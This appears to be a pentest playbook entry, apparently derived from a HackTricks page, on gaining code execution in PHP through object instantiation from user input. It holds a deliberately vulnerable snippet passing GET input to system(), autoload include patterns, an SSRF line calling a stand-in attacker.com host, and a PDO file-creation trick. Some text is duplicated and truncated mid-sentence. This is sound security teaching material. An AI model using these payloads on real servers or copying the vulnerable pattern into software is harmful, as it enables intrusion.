# PHP - RCE abusing object creation: new $\ GET\["a"]\($\ GET\["b"])

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-091F4BDE71E25C56`
> Repository: shishirsub10/hacktricks
> Original path: network-services-pentesting/pentesting-web/php-tricks-esp/php-rce-abusing-object-creation-new-usd_get-a-usd_get-b.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-web/php-tricks-esp/php-rce-abusing-object-creation-new-usd_get-a-usd_get-b.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** Unknown
**Difficulty:** 

## Description

The creation of new arbitrary objects, such as new $_GET"a", can lead to Remote Code Execution (RCE), as detailed in a writeup. This document highlights various strategies for achieving RCE.

## Concept

The creation of new arbitrary objects, such as new $_GET"a", can lead to Remote Code Execution (RCE), as detailed in a writeup. This document highlights various strategies for achieving RCE.

## Objective

Reproduce the documented solution for PHP - RCE abusing object creation: new $\ GET\["a"]\($\ GET\["b"]) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- RCE via Custom Classes or Autoloading
- RCE via Custom Classes or Autoloading (command 2)
- SSRF + Phar Deserialization
- Exploiting PDOs

## Tools

strings, file

## Phases

### exploitation: RCE via Custom Classes or Autoloading

The syntax new $a($b) is used to instantiate an object where $a represents the class name and $b is the first argument passed to the constructor. These variables can be sourced from user inputs like GET/POST, where they may be strings or arrays, or from JSON, where they might present as other types. Consider the code snippet below: In this instance, setting $a to App or App2 and $b to a system command (e.g., uname -a) results in the execution of that command. Autoloading functions can be exploit

```php
class App {
    function __construct ($cmd) {
        system($cmd);
    }
}

class App2 {
    function App2 ($cmd) {
        system($cmd);
    }
}

$a = $_GET['a'];
$b = $_GET['b'];

new $a($b);
```

### exploitation: RCE via Custom Classes or Autoloading (command 2)

The syntax new $a($b) is used to instantiate an object where $a represents the class name and $b is the first argument passed to the constructor. These variables can be sourced from user inputs like GET/POST, where they may be strings or arrays, or from JSON, where they might present as other types. Consider the code snippet below: In this instance, setting $a to App or App2 and $b to a system command (e.g., uname -a) results in the execution of that command. Autoloading functions can be exploit

```php
spl_autoload_register(function ($class_name) {
    include './../classes/' . $class_name . '.php';
});

function __autoload($class_name) {
    include $class_name . '.php';
};

spl_autoload_register();
```

### analysis: **SSRF + Phar Deserialization**

The SplFileObject class enables SSRF through its constructor, allowing connections to any URL: SSRF can lead to deserialization attacks in versions of PHP before 8.0 using the Phar protocol.

```php
new SplFileObject('http://attacker.com/');
```

### exploitation: **Exploiting PDOs**

The PDO class constructor allows connections to databases via DSN strings, potentially enabling file creation or other interactions:

```php
new PDO("sqlite:/tmp/test.txt")
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `network-services-pentesting/pentesting-web/php-tricks-esp/php-rce-abusing-object-creation-new-usd_get-a-usd_get-b.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-web/php-tricks-esp/php-rce-abusing-object-creation-new-usd_get-a-usd_get-b.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
